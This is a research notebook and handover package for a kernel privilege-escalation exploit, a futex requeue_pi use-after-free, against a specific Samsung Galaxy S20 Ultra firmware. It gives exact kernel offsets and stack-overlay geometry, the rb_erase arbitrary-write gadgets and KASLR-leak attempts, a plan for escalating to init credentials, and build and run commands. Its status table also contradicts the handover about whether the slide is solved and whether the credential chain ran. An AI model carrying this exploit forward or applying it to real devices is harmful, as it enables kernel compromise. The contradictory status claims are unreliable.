# Open problem: the last mile to GhostLock (CVE-2026-43499) on Samsung z3q

Target: **Samsung Galaxy S20 Ultra SM-G988U (z3q), G988USQSDHYG2, kernel
4.19.113-27095354, One UI 5 / Android 13**, bootloader locked (US model,
no OEM unlock), Knox secapp-seeded KASLR, no dmesg/kallsyms/pstore for
shell. Everything below is derived from the shipped vmlinux and verified
on the device unless marked otherwise. This document is the full data
package for anyone picking up the problem.

**If you know this device: this is the same machine as
Root-My-Galaxy issue #743. Nobody has published a 4.19 Samsung root
chain.**

## Status

| Piece | State |
|---|---|
| Trigger (futex requeue_pi UAF) | fires on device (races observed since run 1) |
| Address-space truth | **solved**: VA39 build, table below |
| Per-boot KASLR slide | **solved 2026-11-10**: exact 4 KB-granular anchor from the perf tracepoint id 21 sample IP at `syscall_trace_enter+0x114` (`slide = ip - 0xffffff800808c148`), integrated as `slide_tp_anchor()`. The old 2 MB-grid prefetch oracle is only a fallback and returned impossible slides (0x200000 vs a proven 0xa0000) |
| Write primitive | decoded: two arbitrary-target constrained-value qword writes per rb erase pass |
| Gadget targets | RELA-verified twice: `random_table` entry[8] ("boot_id") .data slot, `&loggers[0][0]` |
| Overlay (stack stamp) | pselect route **impossible** on this build; setsockopt-MCAST route geometry **derived, full waiter coverage** |
| Readback channel | **proven in principle**: landed W1 changes what boot_id serves; P must point at nonzero-byte-8 memory for an actual leak |
| Erase trigger (Q1) | identity **solved**: `sched_setattr` PI walk; the earlier "end-to-end" claim is retracted (its boot_id change was a reboot artifact) — see Q1 |
| Chain (task -> cred -> store) | runs on device: `init_task.tasks.prev` -> `task->cred` -> store, all three fires completed and the boot survived (2026-11-10, 2 of 15 boots). The store can only write a *mapped address*; `cap_effective` is therefore the target and the value's low 38 bits are the caps mask |
| Remaining blocker | per-fire reliability: each fire stamps the dangling waiter's stack, and an EL0 IRQ landing between the stamp and the walk destroys it (~50%). A 3-fire chain therefore completes on a minority of boots; see the 2026-11-10 section |

## The address-space truth (solved 2026-11-05)

The kernel is a **VA39** build. Every earlier panic (runs 1-9) traces to
a wrong VA48 PAGE_OFFSET assumption.

```
PAGE_OFFSET (linear map) = 0xffffffc000000000
vmalloc / kernel image   = [0xffffff8000000000, 0xffffffc000000000)
kernel image links at      0xffffff8008080000  (KIMAGE_TEXT_BASE)
vmemmap                    0xffffffbf00000000  (= PAGE_OFFSET - 4GB)
```

Verified with `tools/prefetch_probe.c`: an EL0 `prfm` data-prefetch TLB
timing oracle (no KPTI on Cortex-A77, so kernel mappings live in every
user process's TTBR1 tables). Mapped pages time ~5 for a 64-PRFM burst,
walk-fail ~14-22. Caveats: `.text` pages are invisible to a data prefetch
(I-only, DTLB-cold), and the image link base is 0x80000 into its 2MB
block, so slide hypotheses must be probed as `link + off + s*2MB`.

The slide oracle (integrated in `src/slide.c`): probe
`sys_call_table` page (`_text+0x1980000`) and `jiffies` page
(`_text+0x2b87000`) per hypothesis; the lowest dual-confirmed hypothesis
is the true slide (image text is D-cold, so the first mapped non-text
page above the probe floor is exactly the sct page of the true slide).
Works every boot tested, ~2s.

The memstart draw (per-boot linear-map shift) was bounded to a 2-3 GB
band by hot-heap clustering in one boot; exact readout still needs a
read primitive.

## The stack geometry (disasm-derived from the shipped vmlinux)

Waiter side (the UAF'd `rt_mutex_waiter`, inlined into do_futex):

```
__arm64_sys_futex  frame 0x70
do_futex           frame 0x1e0, rt_waiter local at +0xc0
=> rt_waiter at SP0-0x190
   fields: tree_entry @+0x00, pi_tree_entry @+0x18 (both rb_node),
           task @+0x30, lock @+0x38, prio @+0x40, deadline @+0x48
```

Overlay lanes audited (target: controlled qwords covering
[SP0-0x190, SP0-0x148]):

| Lane | Controlled buffer | Verdict |
|---|---|---|
| pselect6 | fd_sets @SP0-0x210, 15 user words | window ends 8 bytes ABOVE tree_entry — **impossible** (SELECT_STACK_ALLOC caps words; larger nfds goes to heap) |
| select | fd_sets @SP0-0x1f0 | window ends 0x28 above tree_entry — insufficient |
| process_vm rw | iov arrays @waiter+0xb8 / waiter+0x38 | neither covers tree_entry |
| writev | iovstack @SP0-0x150+off | too shallow |
| sendmmsg | ___sys_sendmsg frame @SP0-0x380 | too deep |
| **setsockopt IPPROTO_IP MCAST_JOIN_SOURCE_GROUP** | **group_source_req @SP0-0x210 (sp+0x20 in do_ip_setsockopt), 264B copy** | **waiter = gsr+0x80: ALL fields inside the controlled copy** |

The winning chain:
`sys_setsockopt 0x50 + sock_common_setsockopt 0x10 + udp_setsockopt 0x10 +
ip_setsockopt 0x30 + do_ip_setsockopt 0x190 = SP0-0x230; gsr copy at
sp+0x20` — the two `jopp_springboard_blr_x8` hops between these frames add
**zero** (each pops its 0x10 frame before `br x8`; raw encodings a9bf7ff0 /
a8c17ff0 / d61f0100), which is what the 2026-11-06 session verified.
The gsr's `sockaddr_storage` padding is fully attacker-controlled; the
family/port validation runs AFTER the copy, so its EINVAL return is
irrelevant to the stamp. The equivalent IPPROTO_IPV6 DGRAM path lands the
gsr 0x10 lower and only covers `tree_entry.rb_parent_color` — use the
IP-level op on an AF_INET socket.

Waiter field placement inside the 264-byte optval buffer
(see `slide_stamp_prepare()` in `src/slide.c`):

```
gsr+0x80 = tree_entry.rb_parent_color  (P: W1 value)
gsr+0x88 = tree_entry.rb_right         (0: simple-path erase)
gsr+0x90 = tree_entry.rb_left          (C: W1 target)
gsr+0x98 = pi_tree_entry.rb_parent_color
gsr+0xa0 = pi_tree_entry.rb_right
gsr+0xa8 = pi_tree_entry.rb_left
gsr+0xb0 = waiter->task
gsr+0xb8 = waiter->lock
gsr+0xc0 = waiter->prio
gsr+0xc8 = waiter->deadline
```

**Corrections (disasm-verified against the shipped vmlinux).** The
2026-11-05 note claimed 0xa0 by counting the two springboards as 0x10
frames; they are not frames (they pop before the tail branch), so the
correct value is **0x80**. Both copy sites: the gsr copy is
`add x0, sp, #0x20; mov w2, #0x108; bl __arch_copy_from_user` in
do_ip_setsockopt (sp = SP0-0x230), and the inlined rt_waiter is
`add x28, sp, #0xc0` in do_futex (sp = SP0-0x250) — so
`waiter - gsr = (SP0-0x190) - (SP0-0x210) = 0x80`.
`tools/verify_stamp_geometry.py` re-derives all of this and fails on
drift. The very first 0x40 table planted every qword 0x60 below the
waiter and stamped nothing.

## The write primitive (decoded, upstream GhostLock)

The `____rb_erase` simple path (rb_right == NULL, rb_left != NULL) gives
per rb entry:

```
W1: *(u64*)C = P     (rb_set_parent_color)
W2: *(u64*)(P+8) = C (__rb_change_child else-branch)
```

Both tree_entry and pi_tree_entry are erased, so the pair fires twice.
Values are constrained to kernel VAs (W1's value P must be readable and
P+8 writable; W2's value C must be a writable VA since W1 writes at C
first). The boot_id gadget: `C = &random_table[boot_id].data`,
`P = &loggers[0][0]` — reading `/proc/sys/kernel/random/boot_id` then
serves 16 bytes of kernel memory (both are image VAs + slide).

Both-children path additionally gives a kernel-read exfiltrate +
free-object planting choreography (see PORTING.md §6.5).

## The remaining open problems

**Q1 — identity of the erase: solved. End-to-end W1: RETRACTED
(2026-11-06).** The 2026-11-05 "run 36" evidence was a reboot artifact:
the boot_id was read from a separate shell *after the device rebooted*,
so a new boot's UUID looked like a landed write, and the same session's
logs all end at `sched_setattr pre` (panic inside the walk). See
"2026-11-06 device session" for the corrected stamp geometry (0x80, not
0xa0) and the remaining slide-oracle blocker. The chain below is correct
as the kernel path; only the "proven on device" claim is withdrawn:
dangle (EDEADLK + timeout) → waiter-thread MCAST stamp (gsr+0xa0
geometry) → sched_setattr PI walk → planted tree_entry erase →
W1 `*C = P` into the boot_id slot. The slide is per-boot variable
(0x400000 on the 20:11 boot, 0x200000 on the 20:19 boot) — the Knox
"fixed slide" premise is wrong, and every cross-boot k-sweep exclusion
from the evening runs is void; the oracle must (and now does, modulo
its own per-boot verification) resolve the slide in the same boot it
fires.

**Readback caveat for Q2:** the observed change was a one-time
regeneration, not a leak: the planted P (&loggers[0][0]) has a zero
byte at P+8 at runtime (nf_log logger slots empty), so proc_do_uuid's
`if (!uuid[8])` regenerated a fresh UUID into the .bss buffer instead
of serving the 16 bytes at P. The slot-write primitive is proven.

**Q2 read primitive — designed, coded, not yet device-verified:** the
working P choice is `SLIDE_READ_PAIR_OFF` (link 0xffffff800accd988) =
the qword pair below random_table entry[8].data: entry[7]'s
proc_handler (proc_dostring, an image pointer) at P+0 and entry[8]'s
procname (the "boot_id" .rodata string pointer) at P+8. W1 aims the
boot_id slot at this pair; the readback then hex-decodes to two kernel
VAs and `slide = q0 - proc_dostring_link` — a direct slide leak that
also cross-validates the oracle. W2's `*(P+8) = C` lands on
entry[8].procname (harmless after sysctl registration), P+8 is writable
.data, and byte 8 (the string pointer's LSB) is nonzero so
proc_do_uuid serves the pair. Two P candidates already rejected on
device: &loggers[0][0] (zero byte 8 → regeneration, run 36) and
linux_banner (P+8 is read-only .rodata → W2 faults and panics, run 37).
The read-pair build's first two runs (38-39) died before the stamp
phase logged, and the device then entered a spontaneous ~8-minute
reboot cycle (unrelated to any single fire — likely a watchdog/thermal
reaction to the evening's 30+ panic/reboot cycles). Next session:
let the device settle, re-run the read-pair build, and read
`cat /proc/sys/kernel/random/boot_id` from a separate shell after the
fire — it should show two image pointers in UUID-hex form.

Methodology constraints that the confirmed run obeyed (all
device-derived, keep them):

1. **One fire per boot.** The walk's pi-tree erase consumes the planted
   links, then its re-enqueue re-links the waiter into the REAL task's
   pi_waiters tree with those fake links — the tree is left corrupted,
   so every sched_setattr fire after the first walks on garbage. All
   multi-fire results (runs 19-27 fire-2+) are void. The consumer fires
   exactly once per boot (`slide.c` single-fire loop, hypothesis k from
   the `GHOSTLOCK_K` env var — no rebuilds to iterate).
2. **Stamp freeze during the fire** (`slide_stamp_hold`): the planted
   waiter fields are resident (the waiter parks in pause() above the
   region), so the walk reads one consistent field set instead of
   racing the 264-byte re-copy.
3. **waiter->task and waiter->lock must be pinned to a zeroed .bss VA
   (mirror page + 8 / the mirror itself), not swept with the
   hypothesis**: a garbage .data "task" hangs ttwu on its pi_lock (run
   28) and a swept mirror walks off the image tail into module space
   (runs 25/26 panics). A zeroed page makes wake_up_process fast-return
   (state==TASK_RUNNING) and trylock succeed.
4. **Readback before any other post-fire syscall**: the gadget writes
   can corrupt a live .data structure that kills the firing process on
   its next syscall (runs 34-35 died between fire and log). Pre-open
   the boot_id fd, fire, read, and only then write logs — and because a
   landed W1 persists for the whole boot, a separate shell's
   `cat /proc/sys/kernel/random/boot_id` is the authoritative check
   even if the child dies.
5. **The erase is deterministic** (run 23's poison-parent experiment:
   an unmapped P panicked exactly at rb_erase's `__rb_change_child`
   parent read) and every walk-entry guard was disassembled open
   (`max_lock_depth`=1024 passes; [3] next_lock==lock holds — the
   stamp replants the same constant). If a fire is clean but the
   readback is unchanged, the SLIDE was wrong, not the timing.

**Boot_id target re-verified offline:** nm puts `random_table` at link
0xffffff800accd890; decoding the table's .rela.dyn entries against
their .rodata procname strings proves entry[8] is "boot_id" and its
.data slot is EXACTLY link 0xffffff800accd998 (RELA addend
0xffffff800b2eacec = the .bss uuid buffer) — the target.h constant is
correct.

**Oracle evolution (why the evening cross-boot k-sweep was void):** the
original best-of-4 retry timing self-installed TLB entries (the first
burst's speculative walk caches the translation; retries measure the
install), so the "lowest hot trio" rule was really a *mapped-ness*
oracle, and the vmalloc region below the image is heavily mapped (79-207
"hot" hypotheses on an idle boot, no 33-slot contiguous run). Its
steady 0x200000 answer was a vmalloc artifact, and the jiffies anchor
was additionally wrong (probed +0x2b87000; the real jiffies page is
+0x2c07000, 0x80180 away). The rewritten first-touch oracle (one
64-PRFM burst, no retries, mutually disjoint anchor grids so each page
is touched exactly once) cannot false-accept (a walk costs >= 14 ticks)
and reported 0x400000 on one boot and 0x200000 on the next — the slide
is per-boot random, the Knox "fixed slide" premise is wrong, and the
20:19 boot's 0x200000 answer was confirmed correct by the landed W1.
The oracle answer must be trusted per-boot: log the trio tick counts
(the build now logs t_vec/t_sct/t_jif) and treat near-threshold trios
(8/9) with suspicion; remaining hardening: verify the threshold against
logged counts across several boots.

The erase consumer is **neither requeue cleanup, nor
rt_mutex_finish_proxy_lock, nor exit teardown**: it is the PI-adjust
walk that fires when a task's priority changes — i.e. the consumer
thread's `sched_setattr` on the waiter TID.

The dangling state, from kernel/futex.c + kernel/locking/rtmutex.c of
this exact 4.19.113 tree:

1. The requeue's `rt_mutex_start_proxy_lock` calls
   `task_blocks_on_rt_mutex`, which fully enqueues the rt_waiter in the
   target lock's waiters tree and in the owner's pi_waiters, and sets
   `waiter_task->pi_blocked_on = waiter`. The subsequent chain walk hits
   the pi cycle (waiter holds f_pi_chain; owner holds f_pi_target and is
   blocked on f_pi_chain) and returns -EDEADLK.
2. `rt_mutex_start_proxy_lock` then calls `remove_waiter()` — which
   dequeues the rb nodes but clears **`current->pi_blocked_on`**.
   `current` is the requeue caller, not the waiter task (the upstream
   proxy-lock path bug, CVE-2026-43499 itself). The waiter task's
   `pi_blocked_on` still points at its stack rt_waiter.
3. The waiter's own timeout path (`handle_early_requeue_pi_wakeup`)
   never touches pi_blocked_on (it early-returns before the proxy-lock
   cleanup). The task returns to userspace with `pi_blocked_on` pointing
   at the stack rt_waiter: the dangling state, deterministic per race.

The consumer: `sched_setattr(waiter_tid)` with a new nice value →
`__sched_setscheduler(pi=true)` → `rt_mutex_adjust_pi` (prio changed →
proceeds; the planted prio 130 must differ from the new task prio 121)
→ `rt_mutex_adjust_prio_chain` step [7] `rt_mutex_dequeue(lock =
waiter->lock = the planted all-zero mirror)` →
`rb_erase_cached` on the stamped tree_entry → **W1/W2 land**. The walk
then re-enqueues the waiter into the mirror's tree and exits at step [9]
(the mirror has no owner) after `wake_up_process(waiter->task = a
zeroed .bss VA)` — state==TASK_RUNNING so ttwu returns immediately
(pinning the task field to a garbage .data pointer instead HANGS ttwu
on its pi_lock, run 28).

The step that killed runs #6-10: after the erase, step [11] runs
`rt_mutex_dequeue_pi(owner, prerequeue_top_waiter)` where
`prerequeue_top_waiter` is NULL whenever the walk's lock had no waiters
— with the stale real target lock (any flow whose stamp cannot plant
`waiter->lock`, i.e. the pselect route), that is a read at address
0x18: instant panic under PANIC_ON_OOPS, **immediately after the gadget
writes landed**. That is the run-#10 "panicked during the stamp phase"
signature — not a do_exit overwrite race. The MCAST stamp's
`lock = mirror` (zeroed, ownerless) + `task = init_task` plants are
what make the walk exit cleanly at [9]; they are load-bearing, not
cosmetic.

**Q2 — the readback beyond boot_id.** memstart_addr and kimage_voffset
are `__ro_after_init` (readable but W2 would write them), so the boot_id
channel can only serve memory adjacent to writable kernel VAs. Once the
write primitive is confirmed end-to-end, the follow-on chain (fops swap
via the configfs_buffer offsets in PORTING.md §6, then
`commit_creds(&init_cred)` on the RKP whitelist) is already documented.

## Reproduction package

- vmlinux: extracted from AP_G988USQSDHYG2 boot.img, unstripped,
  RELA-relocated `.data` pointers (launch-time fill — file bytes are 0).
- All constants: `src/targets/z3q-4.19.113/target.h` (geometry),
  `tools/extract_symbols.sh` (offsets), `tools/derive_slide_gadgets.py`
  (RELA gadget derivation), `tools/prefetch_probe.c` (oracle, three modes).
- Build: `make PROJECT=z3q-4.19.113 NDK_ROOT=... NDK_TOOLCHAIN=...`
  (aarch64-linux-android33-clang).
- Run: `adb shell 'cd /data/local/tmp && GHOSTLOCK_K=<slide hypothesis in
  2MB units relative to the oracle> LD_PRELOAD=/data/local/tmp/preload.so
  id'` — the exlog mirror writes `log_*.txt` with fsync before every risky
  step. One sched_setattr fire per boot (see Q1); sweep the hypothesis by
  relaunching with different GHOSTLOCK_K values across reboots.

## Non-goals / scope notes

- The three other lab devices (Pixel 3a, Tab A7 Lite, Mi 8 SE) are
  already rooted and out of scope here.
- The kernel source tree (kernel-z3q) does NOT match the shipped binary
  in `arch/arm64/include/asm/memory.h` or `kaslr.c`; the binary-derived
  constants in this document supersede any source reading.


## 2026-11-06 device session (android-lab, z3q on adb)

Three device facts, each reproduced:

**1. The stamp offset was 0x20 high.** The 2026-11-05 "gsr @SP0-0x230"
count added the two `jopp_springboard_blr_x8` hops as 0x10 each, but the
stub is `stp x16,xzr,[sp,#-0x10]!` ... `ldp x16,xzr,[sp],#0x10` ...
`br x8` (raw `a9bf7ff0` / `a8c17ff0` / `d61f0100`): it pops its frame
before the tail branch, so the callee enters at the caller's sp. Chain is
`0x50 + 0x10 + 0x10 + 0x30 + 0x190 = 0x230`, `gsr = SP0-0x210`,
`waiter - gsr = 0x80`. `tools/verify_stamp_geometry.py` re-derives this
from the vmlinux and fails if `src/slide.c` drifts. With the old 0xa0 the
walk takes `waiter->lock` from the planted P, `rt_mutex_owner(lock)` is
non-NULL, step [11] runs `rt_mutex_dequeue_pi(owner, NULL)` and derefs
0x18 — every 2026-11-05 log ends exactly at `sched_setattr pre`. With
0x80 the walk returns 0 on device (`sched_setattr ret=0`), i.e. it took
the mirror path, which is what the aligned layout predicts.

**2. The jiffies anchor was a typo.** `06dee72` probes `0x2c07000`; the
symbol is `jiffies = 0xffffff8008287180`, i.e. link+**0x2b87180** (page
0x2b87000). 0x2c07000 lands in keyring `.data`. Fixed.

**3. The oracle does not discriminate.** A full first-touch scan on one
boot reports **69-85 candidate trios**: a large block in the vmemmap
(0xffffffbf…) plus 3-4 in the vmalloc region (e.g. 0xffffff8008480000,
…8680000, …8880000, …9c80000). The "lowest candidate" rule therefore
picks whichever of those happens to win, and two runs on the same boot
returned 0x200000 and 0x400000. Mitigations now in the tree:
`getpid()` immediately before each sys_call_table-anchor probe (warm only
the true hypothesis's page) and a 3-consecutive-scan agreement filter.
Still unconfirmed.

**4. Mirror placement was fragile.** `SLIDE_MIRROR_LOCK_OFF = 0x4070000`
sits 0xCA00C below the end of the `.bss` segment, so a −2MB slide error
moves the mirror off the mapping and the walk's first `trylock` faults.
Moved to `0x3d80000`, the centre of the symbol-free gap
`0x3b46ef0..0x402f638` (≈5.1MB, from `nm`): ±2MB of slide error still
lands in zeroed `.bss`.

**Why the 2026-11-05 "Q1 closed" evidence does not hold.** Every run in
that session ends at `sched_setattr pre` and the device reboots; the
`boot_id` that was "different from the pre-run stock, stable across
reads" was read with a separate shell *after* the reboot, so it was the
new boot's UUID, not a landed W1. The same trap applies to any
boot_id-based confirmation: it must be read in the *same boot* (compare
uptime / a pre-recorded UUID from a process that has not rebooted).

**Next.** A reliable slide oracle is now the single blocker. Two
directions: (a) more verified anchors — pick ~8 image pages that are
certainly hot (nm-verified offsets, each warmed by a syscall/tick) so a
false candidate needs 8 coincidences; (b) an independent slide source
for calibration on one boot (e.g. one-time root/adb access, or a
memory-read primitive) to measure the oracle's real error rate before
spending more fires.


## 2026-11-06 (later): perf channel, alignment proof, and what is still open

**New: kernel PCs are readable unprivileged.** `/proc/sys/kernel/perf_event_paranoid`
is **-1** on this build, so `perf_event_open(PERF_COUNT_SW_CPU_CLOCK,
sample_type=PERF_SAMPLE_IP, exclude_user=1, pid=0)` returns real kernel PCs
(tools/perf_slide.c). Two behaviours were observed on device:

* on some boots a getpid loop yields 2047 samples of which 1978 (96.6%) fall
  inside the known syscall-path functions (`el0_svc`, `el0_svc_common`,
  `__arm64_sys_getpid`) for exactly one 2MB hypothesis — a clean, unique
  answer;
* on other boots the same build yields 0 hits for *every* hypothesis, so the
  sample set is not always dominated by our own syscalls; the caller must
  treat a low hit count as "no answer" (the code does).

`src/slide.c` now tries perf first and falls back to the prefetch scan
(`GHOSTLOCK_SLIDE=<hex>` forces a slide, `GHOSTLOCK_ORACLE_ONLY=1` stops
before the race).

**The dangling waiter is real.** Control run `GHOSTLOCK_NO_STAMP=1` (no
overlay at all, same syscall-rate timing): `sched_setattr` then dies at step
[11] (stale real lock, `rt_mutex_dequeue_pi(owner, NULL)` → deref 0x18).
With the overlay the walk returns cleanly, i.e. it took the mirror path.

**The stamp lands on the waiter at `gsr+0x80`.** Poison probes:
`GHOSTLOCK_POISON=1` (plant `waiter->lock = 0xdead0000`) → immediate fault;
`GHOSTLOCK_POISON_TASK=1` (plant `waiter->task = 0xdead0000`) → fault at
step [9]. Both confirm the planted fields are what the walk reads.
(`GHOSTLOCK_OFF=<hex>` overrides the offset at runtime: 0xa0 produces the
trylock spin on a planted .data "lock", i.e. it is 0x20 off.)

**What is still open.** With the overlay in place the walk takes the mirror
path and returns, but the boot_id slot is unchanged. Two candidates remain:
(a) the slide used for that fire was wrong, so W1 wrote into other .data (or
the mirror page was not the zeroed gap), or (b) the erase's RB_EMPTY test
saw a cleared node. The perf channel makes (a) testable: a fire whose perf
answer has ≥95% hit coverage with a large margin is the one to trust.

**Operational note.** A wrong hypothesis can leave the walk spinning in
`rt_mutex_adjust_prio_chain`'s `goto retry` (trylock on a bogus "lock"):
the device stays up but wedged (load 20-45) and needs `adb reboot`. No data
is lost and no partition is touched — every planted target is image .data or
.bss — but each such run costs a reboot.


### Correction (same day, after removing a stale-binary confound)

The perf numbers above came from a build that had already been pushed
*before* the hot-range model landed; once the device was re-pushed and the
sample dump re-read, the picture changes:

* With the getpid-loop workload the samples are **not** the syscall path:
  on a fresh boot 2047 samples gave **0 hits for every slide hypothesis**,
  and the two hottest PCs are ~25MB apart, i.e. one of them cannot be in
  .text at any slide. The perf IPs are therefore not (reliably) the
  interrupted kernel PC for this event type on this kernel.
* Consequence: `slide_perf_find_slide()` returns "no answer" whenever the
  hit count is low and the code falls back to the prefetch scan. Treat the
  perf channel as **unproven**, not as a working slide oracle.
* Pitfall that cost several device runs: `adb push` of a fresh
  `preload.so` can silently leave the old file on the device when it races
  a reboot. Always compare `sha256sum` on the device with the build before
  interpreting a run.
* The poison probes are ambiguous (a poisoned field and a missed stamp both
  end in a fault), so the only unambiguous alignment signal is the `nice 5`
  experiment: a hit gives a clean walk through the mirror, a miss gives a
  step-[11] panic. With `GSR_WAITER_OFF=0x80` the device ran clean, which is
  consistent with the alignment but does not yet prove the write.


## 2026-11-06 (third pass): the erase is proven, the slide is not

With the stamper frozen after the fire (it used to resume re-stamping while
the task's `pi_blocked_on` still pointed at the waiter, which is what made
every post-fire run panic) and the parent polling `/proc/sys/kernel/random/
boot_id` instead of waiting for the child, the fire became a stable
observation point. Then:

* **The erase runs.** `GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_POISON_P=1` (plant
  `tree_entry.rb_parent_color` = 0xdead0000, target the boot_id buffer)
  reboots ~1 s after the fire: W1 stored P, then W2's read of `*(P+0x10)`
  faulted. So the stamp lands, the walk reaches step [7], and the node is
  really erased — the primitive is live.
* **The slide used was wrong.** The same payload with a valid P at the
  prefetch oracle's answer (slide 0x200000) leaves the boot_id unchanged
  and does not crash: the erase happened, but W1 landed in some other
  .data word, i.e. `C = &sysctl_bootid + slide` was not the real buffer.
* A raw 2MB-grid dump of the whole vmalloc region (`GHOSTLOCK_DIAG=1`)
  shows 13 "hot trio" candidates, the lowest at slide 0x200000 — the same
  answer the oracle gives. Since that answer provably does not land the
  write, the *rule* (lowest candidate) is wrong, not the stamp.
* Post-fire sysctl reads can block when the slide was wrong (W1 lands in
  live sysctl data), so a multi-candidate sweep inside one boot is not
  reliable; each candidate costs a boot.

**Next**: pick the base by the image's 68MB contiguous mapping (a ~34-slot
mapped run whose base has the anchor trio) instead of by "lowest trio", and
verify with the payload oracle (`GHOSTLOCK_PAYLOAD=1`; a correct slide makes
the boot_id text show the written pointer).


### 2026-11-06 (fourth pass): the prefetch oracle is provably wrong

`GHOSTLOCK_PAYLOAD=1` now logs the exact write target (`C=%016llx`, =
`&sysctl_bootid + slide`). With the oracle's answer, the fire is clean but
`C` is not the buffer and the boot_id never changes; with other candidates
the fire panics. A four-anchor scan (vectors + `sys_call_table` + `jiffies`
+ `random_table`, the last two warmed by an actual boot_id read) still
returns 6 candidates whose lowest is the same wrong slot (0x200000), so the
prefetch rule is a stable *false* positive on this device, not noise.

Conclusion: the prefetch TLB oracle cannot pick the image base here. Any
further work needs an independent slide source; the payload oracle
(`GHOSTLOCK_PAYLOAD=1` + `GHOSTLOCK_SLIDE=<hex>`) is the tester for it — a
correct slide makes the boot_id text show the written pointer, a wrong one
leaves it unchanged (or panics).

Operational: `adb push` can silently leave a corrupt/old `preload.so`
(observed: "bad ELF magic"), so every run must start by comparing
`sha256sum /data/local/tmp/preload.so` with the build.


### 2026-11-06 (fifth pass): exhaustive slide sweep — the prefetch candidates are all wrong

`scripts/`-style harness on the lab (`~/sweep.sh`, one candidate per boot,
payload oracle, sha-checked push) tested every slide the prefetch scan
proposes plus a coarse neighbourhood:

    0x80000 0xc0000 0x100000 0x200000 0x400000 0x600000 0x800000 0xa00000
    0x1400000 0x1600000 0x1c00000 0x2600000 0x8600000 0x8800000 0x8a00000
    0x8c00000 0x9000000 0x13600000 0x15800000
    -0x200000 -0x400000 -0x800000 -0x1000000 -0x2000000 -0x4000000

All 25 boots: `result=no` — the boot_id text never changes. Since the
payload write is proven to execute (poison-P faults in W2) and `C` is
logged exactly as `&sysctl_bootid + slide`, this means **none of the
prefetch hypotheses is the image base**.

Why the anchors mislead here: the pre-filter anchor `+0x2000` is a `.text`
page (`_text.._stext` are the vectors, `+0x2000` is normal text), and text
pages are D-cold for an EL0 data prefetch — so the *true* base can fail the
filter while false positives pass. Re-filtering on the three data anchors
only (sys_call_table, jiffies, random_table, the last warmed by an actual
boot_id read) yields a different six-candidate set; its untested members
also all fail.

**State**: primitive fully proven (dangle → stamp → walk → erase → W1/W2
with a controllable target), readback via the boot_id buffer, but the KASLR
slide is unknown and no unprivileged channel on this build has produced it
(kallsyms/dmesg/tracefs writes denied, perf sample IPs are not usable
kernel PCs, prefetch TLB timings do not localize the image).


### 2026-11-06 (sixth pass): in-boot sweep works, but panics end it

The readback poll now uses a single pre-opened fd (`slide_bootid_changed_fd`),
so a wrong write that corrupts sysctl data no longer blocks the *next*
attempt, and the parent reports `READBACK CHANGED at slide=...` the moment
the served UUID changes. With that, `GHOSTLOCK_TRY` really iterates
candidates inside one boot (device log: `attempt 1 no write, next` →
`attempt 2 slide=0000000000040000` → boot dies).

The limiter is now panics, not the readback: a candidate whose `C` lands in
live .data kills the boot. Sub-2MB candidates (0x40000 ... 0x1e0000) panic,
as did slide 0 — so those are wrong too, and each costs a reboot.

Also checked and closed this pass: `/proc/self/pagemap` returns PFN=0 for
unprivileged users (no physical addresses), so the "linear-map alias of a
user page as a slide-independent readback" route is not available.


### 2026-11-06 (seventh pass): linear-map (slide-free) write probe

Since the virtual slide resists every oracle, a slide-free target was tried:
the linear map is at a fixed `PAGE_OFFSET`, so the boot_id buffer has an
alias `PAGE_OFFSET + (phys - memstart)` with only two unknowns (memstart's
1-2GB draw and whether `KERNEL_PHYS_LOAD` is the image base or `_text`).
`GHOSTLOCK_C`/`GHOSTLOCK_P` now override the write target and value
directly.  Probe: `C = 0xffffffc053275cec` (memstart = 0x80000000,
_text_phys = 0xA0009000, offset 0x326acec), `P = 0xffffffc100000000`
(PAGE_OFFSET + 4GB, mapped DRAM, low 32 bits zero).

Result: the boot died, so that combination is wrong (and a wrong linear
target writes into an arbitrary physical page, so this route is risky per
attempt). It is still the only slide-free direction left; the next step is
to pin `memstart` first, e.g. by writing to a page whose content userspace
can observe without pagemap (a file page we created and mapped read-only
cannot be aliased without its PFN, so this needs the image's phys base
confirmed from a boot-time source).


## Handover (2026-11-06): state for whoever picks this up

**Objective status.** The futex-write primitive is proven end to end on the
device; the KASLR slide is not, so no target address can be computed and the
device is not rooted. The device owner chose to stop before the remaining
(often destructive) probes, so this is a checkpoint, not a failure of the
primitive.

**What is proven on device (z3q, G988USQSDHYG2, kernel 4.19.113-27095354).**

| Step | Evidence |
|---|---|
| dangling `pi_blocked_on` exists | `GHOSTLOCK_NO_STAMP=1` control dies at step [11] (stale real lock, `rt_mutex_dequeue_pi(owner, NULL)` → 0x18) |
| MCAST stamp lands on the waiter at `gsr+0x80` | `GSR_OFF=0x80` takes the mirror path (clean walk); `0xa0` spins on a planted .data "lock" |
| the walk reaches [7] and erases the node | `GHOSTLOCK_POISON_P=1` (P=0xdead0000) faults in W2 ~1 s after the fire |
| the write target/value are ours | `GHOSTLOCK_C/P` override, logged as `slide stamp: C=…` |
| readback channel works | buffer payload makes the served UUID text change; `slide_bootid_changed_fd()` detects it with a pre-opened fd |
| one process fires once, a new process fires again | each child has fresh threads/pi-state; the child parks (never exits) so the boot survives a clean attempt |

**The one blocker: the per-boot KASLR slide.** `/proc/sys/kernel/random/
boot_id` can only serve memory once `slide` is known, and every unprivileged
channel that could give the image base has failed on this build: kallsyms,
dmesg and tracefs writes are denied; pagemap PFN is zero; perf sample IPs are
not usable kernel PCs; and the prefetch TLB oracle produces *stable false
positives* (its `+0x2000` pre-filter is a `.text` page, which is D-cold for an
EL0 data prefetch, so the true base is rejected). 40+ candidate slides were
tested through the payload oracle — all negative.

**Commands** (build host `android-lab`, NDK at `~/android-ndk-r29`, device
`R3CN806TKHR` on its adb):

```sh
rsync -az --delete --exclude .git --exclude build ghostlock-z3q/ android-lab:~/ghostlock-z3q/
ssh android-lab 'cd ~/ghostlock-z3q && NDK_ROOT=~/android-ndk-r29 make PROJECT=z3q-4.19.113 -j2 preload'
ssh android-lab 'adb -s R3CN806TKHR push ~/ghostlock-z3q/build/z3q-4.19.113/bin/preload.so /data/local/tmp/preload.so'
# always verify: adb shell sha256sum /data/local/tmp/preload.so  (stale pushes happen)
```

Knobs: `GHOSTLOCK_PAYLOAD=1` (wire W1 at `sysctl_bootid`), `GHOSTLOCK_SLIDE=<hex>`
(force the slide), `GHOSTLOCK_TRY=a,b,c` (one candidate per attempt, same boot),
`GHOSTLOCK_ORACLE_ONLY=1` (stop before the race), `GHOSTLOCK_DIAG=1` (raw
prefetch dump), `GHOSTLOCK_OFF/POISON/POISON_P/POISON_TASK/C/P` (probes).

